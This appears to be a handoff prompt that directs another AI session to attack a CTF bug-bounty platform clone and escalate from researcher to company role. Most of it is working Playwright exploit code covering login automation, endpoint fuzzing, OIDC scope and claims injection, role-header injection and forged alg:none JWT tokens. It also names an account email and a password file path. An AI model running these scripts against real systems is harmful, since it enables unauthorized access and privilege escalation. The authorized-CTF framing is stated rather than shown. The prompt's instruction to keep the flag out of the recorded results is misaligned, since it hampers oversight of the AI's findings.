# Pass 40 — VM Handoff Prompt

Copy this entire prompt into the VM Claude session. It is self-contained.

---

## CONTEXT

You are an authorized security researcher in Intigriti's "Capture Our Flag"
CTF program. The target is `app.pwn.intigriti.rocks` — a sandboxed bug bounty
platform clone. No real user data exists. This is a CTF and you have explicit
authorization to test everything within `*.pwn.intigriti.rocks`.

**Goal**: Read the `pocDescription` field from submission `FLAGPROJECT-MSH5B19R`.
This submission requires COMPANY role access. We currently have RESEARCHER role.

**Account**: ogunlanadayo01187@gmail.com (password should be in env or on disk)

**Rules**:
- Send `X-Intigriti-Username: treyky` on every request to `*.pwn.intigriti.rocks`
- Minimum 2.5 seconds between requests
- If you find the flag string, write it to `/tmp/flag.txt` ONLY. Do NOT put it in the results file.
- Write all other results to `vm-results/40-fresh-eyes-results.md`

**Architecture summary**:
- Duende BFF (Backend-For-Frontend) at `app.pwn.intigriti.rocks`
- Duende IdentityServer at `login.pwn.intigriti.rocks`
- External API at `api.pwn.intigriti.rocks`
- Single OIDC client: `bff-init` (confidential, PAR-required)
- Researcher SPA served from `/researcher/`
- Session cookie: `__Host-Intigriti.Web.Researcher` (ASP.NET Core Data Protection)
- CSRF cookie: `__Host-Intigriti.CsrfToken.Researcher`
- BFF management endpoints require `X-CSRF: 1` header
- YARP reverse proxy routes `/api/*` to backend, attaches tokens per-route
- Seven roles: RESEARCHER, COMPANY, TRIAGE, SUPPORT, REWARD_SYSTEM, BOT, DEVELOPER

**What 39 prior passes proved**:
- Every `/api/core/researcher/*` endpoint is locked to researcher role
- IdP is hardened: single client, all grants need client_secret
- VPN is reachability gate only, not role gate
- AWS Cognito has zero S3 permissions
- All `/ai/*` endpoints return 403 for researcher
- SignalR hub has 0 invokable methods
- Off-VPN access returns 403 from CloudFront
- Company external API returns 401 (needs company PAT)

---

## EXECUTION PLAN

Execute these tests IN ORDER. Each builds on the previous. Record ALL outputs.

### PHASE 1: Intelligence Gathering (do ALL of these first)

**1A. Authenticate and get fresh cookies**

```python
from playwright.sync_api import sync_playwright
import time, os, json

BASE = "https://app.pwn.intigriti.rocks"

with sync_playwright() as p:
    browser = p.chromium.launch(headless=True)
    ctx = browser.new_context(extra_http_headers={"X-Intigriti-Username": "treyky"})
    page = ctx.new_page()

    page.goto(f"{BASE}/auth/dashboard", wait_until="networkidle", timeout=60000)
    time.sleep(3)

    # Login if at IdP
    if "login.pwn" in page.url:
        email_el = page.locator('input[name="Input.Email"], input[type="email"]')
        if email_el.count() > 0:
            email_el.first.fill("ogunlanadayo01187@gmail.com")
            page.locator('button[type="submit"]').first.click()
            page.wait_for_load_state("networkidle", timeout=15000)
            time.sleep(2)

        pw = os.environ.get("INTIGRITI_PASSWORD", "")
        if not pw:
            for path in ["/home/ubuntu/.intigriti_password", "/tmp/.pw"]:
                try: pw = open(path).read().strip(); break
                except: pass

        if pw:
            pw_el = page.locator('input[type="password"]')
            if pw_el.count() > 0:
                pw_el.first.fill(pw)
                page.locator('button[type="submit"]').first.click()
                page.wait_for_load_state("networkidle", timeout=30000)
                time.sleep(3)

    # Verify we have cookies
    cookies = ctx.cookies()
    for c in cookies:
        print(f"  {c['name']} = {c['value'][:50]}... (domain={c['domain']})")

    # Export cookies for use in curl commands later
    researcher_cookie = ""
    csrf_cookie = ""
    for c in cookies:
        if c["name"] == "__Host-Intigriti.Web.Researcher":
            researcher_cookie = c["value"]
        if c["name"] == "__Host-Intigriti.CsrfToken.Researcher":
            csrf_cookie = c["value"]

    if not researcher_cookie:
        print("FATAL: No session cookie. Login failed.")
        browser.close()
        exit(1)

    print(f"\nAuthenticated. Cookie length: {len(researcher_cookie)}")
```

KEEP THIS BROWSER CONTEXT OPEN. Use it for all subsequent Playwright tests.

**1B. /bff/user with X-CSRF: 1 — THE MOST IMPORTANT CALL**

This has NEVER been tested properly. It returns every claim the BFF sees.

```python
    # Still inside the same Playwright context from 1A
    api = ctx.new_page()
    api.set_extra_http_headers({
        "X-CSRF": "1",
        "X-Intigriti-Username": "treyky",
        "Accept": "application/json"
    })

    resp = api.goto(f"{BASE}/bff/user")
    print(f"\n=== /bff/user: {resp.status} ===")
    bff_user = resp.text()
    print(bff_user[:5000])
    # RECORD THIS ENTIRE RESPONSE. It's the blueprint.
    time.sleep(3)
```

Expected format: JSON array like `[{"type":"sub","value":"..."},{"type":"role","value":"researcher"}]`

**RECORD**: every claim type and value. Look for: `sub`, `role`, `roles`,
`scope`, `name`, `email`, `amr`, `auth_time`, `idp`, `sid`, `aud`.

**1C. /bff/diagnostics**

```python
    resp = api.goto(f"{BASE}/bff/diagnostics")
    print(f"\n=== /bff/diagnostics: {resp.status} ===")
    print(resp.text()[:5000])
    time.sleep(3)
```

**1D. Company portal probe — THE KEY DISCOVERY TEST**

Duende BFF v4 supports multiple frontends. The researcher SPA is at
`/researcher/`. Check whether a company frontend exists.

```python
    portals = ["company", "triage", "support", "admin", "internal",
               "developer", "bot", "dashboard"]
    for portal in portals:
        for suffix in ["/", "/index.html", f"/assets/config/env.json",
                       "/bff/user", "/bff/login"]:
            url = f"{BASE}/{portal}{suffix}"
            resp = api.goto(url)
            status = resp.status
            body = resp.text()[:500]

            # Interesting: anything that's NOT a 404 or the researcher SPA fallback
            if status != 404:
                is_researcher_spa = '<app-root>' in body and 'researcher' in body.lower()
                if not is_researcher_spa or portal != "researcher":
                    print(f"[{status}] {url}")
                    print(f"  Body: {body[:200]}")
            time.sleep(2)
```

**What to look for**:
- 200 with `<app-root>` and "company" in the HTML → COMPANY SPA EXISTS
- 302 to `/auth/company` → company frontend redirects to auth
- 200 with JSON (env.json) → company frontend config
- 200 on `/company/bff/user` → company frontend management endpoint

**1E. Source map**

```python
    # Check if main.js.map exists (would reveal full unminified source)
    resp = api.goto(f"{BASE}/researcher/main.js.map")
    print(f"\nmain.js.map: {resp.status}")
    if resp.status == 200:
        print("*** SOURCE MAP EXISTS! Save it immediately. ***")
        with open("vm-results/main.js.map", "w") as f:
            f.write(resp.text())
    time.sleep(3)
```

**1F. env.json for researcher portal**

```python
    resp = api.goto(f"{BASE}/researcher/assets/config/env.json")
    print(f"\nenv.json: {resp.status}")
    print(resp.text()[:3000])
    time.sleep(3)
```

**1G. embedded.pwn probe**

```python
    for url in ["https://embedded.pwn.intigriti.rocks/",
                 "https://embedded.pwn.intigriti.rocks/researcher/"]:
        try:
            resp = api.goto(url, timeout=15000)
            print(f"\n{url}: {resp.status}")
            print(resp.text()[:500])
        except Exception as e:
            print(f"\n{url}: {e}")
        time.sleep(3)
```

---

### PHASE 2: The Company Auth Flow (Main Attack)

Based on Phase 1 results, execute ONE of these paths:

**IF a company portal was found in 1D** → navigate to it, authenticate through
its auth flow, and access the submission from there.

**IF no company portal** → proceed with this:

**2A. Complete /auth/company in Playwright with full redirect capture**

```python
    # Capture ALL network activity
    flow_log = []
    def capture(response):
        entry = {"url": response.url[:300], "status": response.status}
        sc = response.header_value("set-cookie")
        if sc: entry["set_cookie"] = sc[:300]
        loc = response.header_value("location")
        if loc: entry["location"] = loc[:300]
        flow_log.append(entry)

    flow_page = ctx.new_page()
    flow_page.on("response", capture)

    print("\n=== COMPANY AUTH FLOW ===")
    try:
        flow_page.goto(
            f"{BASE}/auth/company?redirect=/submissions/FLAGPROJECT-MSH5B19R",
            wait_until="networkidle", timeout=60000
        )
    except Exception as e:
        print(f"Flow error: {e}")

    print(f"Final URL: {flow_page.url}")
    print(f"Captured {len(flow_log)} responses:")
    for i, r in enumerate(flow_log):
        print(f"  [{r['status']}] {r['url']}")
        if r.get("set_cookie"): print(f"    SET-COOKIE: {r['set_cookie']}")
        if r.get("location"):   print(f"    LOCATION: {r['location']}")

    # Check ALL cookies after the flow
    print("\n=== COOKIES AFTER COMPANY FLOW ===")
    for c in ctx.cookies():
        print(f"  {c['name']} = {c['value'][:60]}... (domain={c['domain']})")
        if "company" in c["name"].lower():
            print(f"  *** COMPANY COOKIE! ***")

    flow_page.close()
    time.sleep(3)
```

**2B. Post-flow /bff/user**

```python
    resp = api.goto(f"{BASE}/bff/user")
    print(f"\n=== /bff/user AFTER company flow: {resp.status} ===")
    bff_user_after = resp.text()
    print(bff_user_after[:5000])

    if bff_user_after != bff_user:
        print("\n*** CLAIMS CHANGED! ***")
    time.sleep(3)
```

**2C. Try the target submission through every path**

```python
    TARGET = "FLAGPROJECT-MSH5B19R"
    paths = [
        f"/api/core/researcher/submissions/{TARGET}",
        f"/api/core/submissions/{TARGET}",
        f"/api/core/company/submissions/{TARGET}",
        f"/api/company/submissions/{TARGET}",
        f"/api/submissions/{TARGET}",
        f"/api/core/triage/submissions/{TARGET}",
        f"/api/external/company/v1/submissions/{TARGET}",
    ]

    for path in paths:
        resp = api.goto(f"{BASE}{path}")
        print(f"\n[{resp.status}] {path}")
        body = resp.text()
        if resp.status == 200 and ("pocDescription" in body or "flag" in body.lower()):
            print("!!! FLAG DATA !!!")
            with open("/tmp/flag.txt", "w") as f:
                f.write(body)
        elif resp.status not in [403, 404]:
            print(f"  Body: {body[:500]}")
        time.sleep(2.5)
```

---

### PHASE 3: Unauthenticated/Alt-Auth Access (Test Theory C)

Test whether any routes work WITHOUT auth or with different auth combinations.

```python
    # Test without cookies and without X-CSRF
    noauth = ctx.new_page()
    noauth.set_extra_http_headers({"X-Intigriti-Username": "treyky"})

    unauth_paths = [
        f"/api/core/submissions/{TARGET}",
        f"/api/submissions/{TARGET}",
        f"/api/core/company/submissions/{TARGET}",
        f"/api/external/company/v1/submissions/{TARGET}",
        f"/api/graphql",
        f"/api/core/graphql",
    ]

    # First: WITH cookies, WITHOUT X-CSRF (testing anti-forgery bypass)
    print("\n=== WITHOUT X-CSRF (cookies present) ===")
    for path in unauth_paths:
        resp = noauth.goto(f"{BASE}{path}")
        print(f"[{resp.status}] {path}")
        if resp.status not in [401, 403, 404]:
            print(f"  Body: {resp.text()[:500]}")
        time.sleep(2.5)

    # Then: create a FRESH context with NO cookies at all
    fresh_ctx = browser.new_context(extra_http_headers={"X-Intigriti-Username": "treyky"})
    fresh = fresh_ctx.new_page()

    print("\n=== COMPLETELY UNAUTHENTICATED ===")
    for path in unauth_paths:
        resp = fresh.goto(f"{BASE}{path}")
        print(f"[{resp.status}] {path}")
        if resp.status not in [401, 403, 404]:
            body = resp.text()
            print(f"  Body: {body[:500]}")
            if "pocDescription" in body:
                with open("/tmp/flag.txt", "w") as f:
                    f.write(body)
                print("!!! FLAG !!!")
        time.sleep(2.5)

    fresh_ctx.close()
```

---

### PHASE 4: Scope/Claim Injection (Test Theory B Fallback)

If Phase 2 showed no claim change, try injecting OIDC parameters:

```python
    from urllib.parse import urlencode, quote

    injections = [
        # Scope injection — request company scopes
        {"scope": "openid company:read core_platform:read"},
        {"scope": "openid profile company:submissions:read"},

        # Claims parameter — request role=company in ID token
        {"claims": '{"id_token":{"role":{"value":"company"}}}'},
        {"claims": '{"id_token":{"roles":{"values":["company"]}}}'},

        # ACR values
        {"acr_values": "company"},

        # Prompt=consent — might show scope selection
        {"prompt": "consent"},
    ]

    for params in injections:
        qs = urlencode({**params, "redirect": "/"})
        url = f"{BASE}/auth/company?{qs}"
        print(f"\nInjecting: {params}")

        inj_page = ctx.new_page()
        try:
            inj_page.goto(url, wait_until="networkidle", timeout=30000)
            final = inj_page.url
            print(f"  Final: {final[:200]}")
            if "login.pwn" in final:
                for key in params:
                    if key in final:
                        print(f"  *** '{key}' FORWARDED TO IDP! ***")
        except Exception as e:
            print(f"  Error: {e}")
        inj_page.close()
        time.sleep(3)

        # Check if claims changed
        resp = api.goto(f"{BASE}/bff/user")
        post = resp.text()
        if post != bff_user:
            print("  *** CLAIMS CHANGED! ***")
            print(f"  New: {post[:500]}")
        time.sleep(3)
```

---

### PHASE 5: BFF Login Endpoint

The standard Duende BFF login endpoint. Different from `/auth/company`.

```python
    bff_login_tests = [
        f"{BASE}/bff/login",
        f"{BASE}/bff/login?returnUrl=/auth/company",
        f"{BASE}/bff/login?returnUrl=/submissions/{TARGET}",
        f"{BASE}/company/bff/login",
        f"{BASE}/bff/login?acr_values=company",
    ]

    for url in bff_login_tests:
        login_page = ctx.new_page()
        login_page.set_extra_http_headers({
            "X-CSRF": "1", "X-Intigriti-Username": "treyky"
        })
        try:
            resp = login_page.goto(url, wait_until="networkidle", timeout=30000)
            print(f"\n[{resp.status if resp else '?'}] {url}")
            print(f"  Final: {login_page.url[:200]}")
        except Exception as e:
            print(f"\n{url}: {e}")
        login_page.close()
        time.sleep(3)
```

---

### PHASE 6: Path Fuzzing with Fresh Thinking

Focus on paths we've NEVER tried, informed by the YARP architecture:

```python
    fresh_paths = [
        # Company frontend API paths (if multi-frontend)
        f"/company/api/core/submissions/{TARGET}",
        f"/company/api/submissions/{TARGET}",

        # Sub-resource access (might have different auth)
        f"/api/core/researcher/submissions/{TARGET}/pocDescription",
        f"/api/core/researcher/submissions/{TARGET}/details",
        f"/api/core/researcher/submissions/{TARGET}/flyout-info",
        f"/api/core/researcher/submissions/{TARGET}/events",
        f"/api/core/researcher/submissions/{TARGET}/attachments",
        f"/api/core/researcher/submissions/{TARGET}/collaborators",
        f"/api/core/researcher/submissions/{TARGET}/messages",

        # File/attachment API (might serve content without role check)
        f"/api/file/submissions/{TARGET}",

        # Agent/AI endpoints
        f"/api/agents/submissions/{TARGET}",
        f"/api/agents/submission/{TARGET}/content",

        # Versioned paths
        f"/api/v2/submissions/{TARGET}",
        f"/api/core/v2/submissions/{TARGET}",

        # Internal/admin
        f"/api/core/internal/submissions/{TARGET}",
        f"/api/internal/submissions/{TARGET}",
        f"/api/admin/submissions/{TARGET}",

        # Without role prefix
        f"/api/core/submissions/{TARGET}",
        f"/api/submissions/{TARGET}",
    ]

    for path in fresh_paths:
        resp = api.goto(f"{BASE}{path}")
        if resp.status not in [404]:
            body = resp.text()
            print(f"[{resp.status}] {path}")
            if resp.status == 200:
                print(f"  Body: {body[:500]}")
                if "pocDescription" in body:
                    with open("/tmp/flag.txt", "w") as f:
                        f.write(body)
                    print("!!! FLAG !!!")
        time.sleep(2.5)
```

---

### PHASE 7: Header Injection & Token Forgery

```python
    import base64

    def b64url(data):
        if isinstance(data, str): data = data.encode()
        return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

    now = int(time.time())

    # Role header injection through BFF proxy
    for hdr, val in [
        ("X-Role", "company"), ("X-User-Role", "company"),
        ("X-Forwarded-Role", "company"), ("X-Intigriti-Role", "company"),
        ("X-Account-Type", "company"), ("X-Forwarded-Groups", "company"),
    ]:
        inj = ctx.new_page()
        inj.set_extra_http_headers({
            "X-CSRF": "1", "X-Intigriti-Username": "treyky",
            "Accept": "application/json", hdr: val
        })
        resp = inj.goto(f"{BASE}/api/core/submissions/{TARGET}")
        if resp.status not in [403, 404]:
            print(f"[{resp.status}] {hdr}: {val}")
            if resp.status == 200:
                print(f"  Body: {resp.text()[:500]}")
        inj.close()
        time.sleep(1.5)

    # alg:none JWT via X-Intigriti-LocalAccessToken (embedded mode header)
    hdr_none = b64url(json.dumps({"alg":"none","typ":"JWT"}))
    for role in ["company", "triage"]:
        payload = b64url(json.dumps({
            "sub":"treyky", "role":role, "roles":[role],
            "iss":"https://login.pwn.intigriti.rocks",
            "aud":"https://app.pwn.intigriti.rocks",
            "iat":now, "exp":now+3600
        }))
        token = f"{hdr_none}.{payload}."

        for hdr_name in ["Authorization", "X-Intigriti-LocalAccessToken"]:
            tok_page = ctx.new_page()
            tok_page.set_extra_http_headers({
                "X-CSRF": "1", "X-Intigriti-Username": "treyky",
                hdr_name: f"Bearer {token}"
            })
            resp = tok_page.goto(f"{BASE}/api/core/submissions/{TARGET}")
            if resp.status not in [401, 403]:
                print(f"[{resp.status}] {hdr_name} alg:none role={role}")
                print(f"  Body: {resp.text()[:500]}")
            tok_page.close()
            time.sleep(2.5)
```

---

## RECORDING

Write ALL results to `vm-results/40-fresh-eyes-results.md`.

Structure the results file as:
```
# Pass 40 Results

## Phase 1: Intelligence
### /bff/user claims
[full response]

### Portal probe
[results for each portal/path]

### Source map
[exists or not]

### env.json
[contents]

## Phase 2: Company Auth Flow
### Redirect chain
[every step]

### Post-flow claims
[/bff/user response after company flow]

### Cookie changes
[any new cookies]

### Target access attempts
[status for each path]

## Phase 3: Unauthenticated access
[results]

## Phase 4-7: [as applicable]
```

**Priority finding**: The `/bff/user` claim structure is THE most critical
output. Everything else depends on what it reveals.

**If you find the flag**: write the flag string to `/tmp/flag.txt` ONLY.
Do NOT include it in the results file.
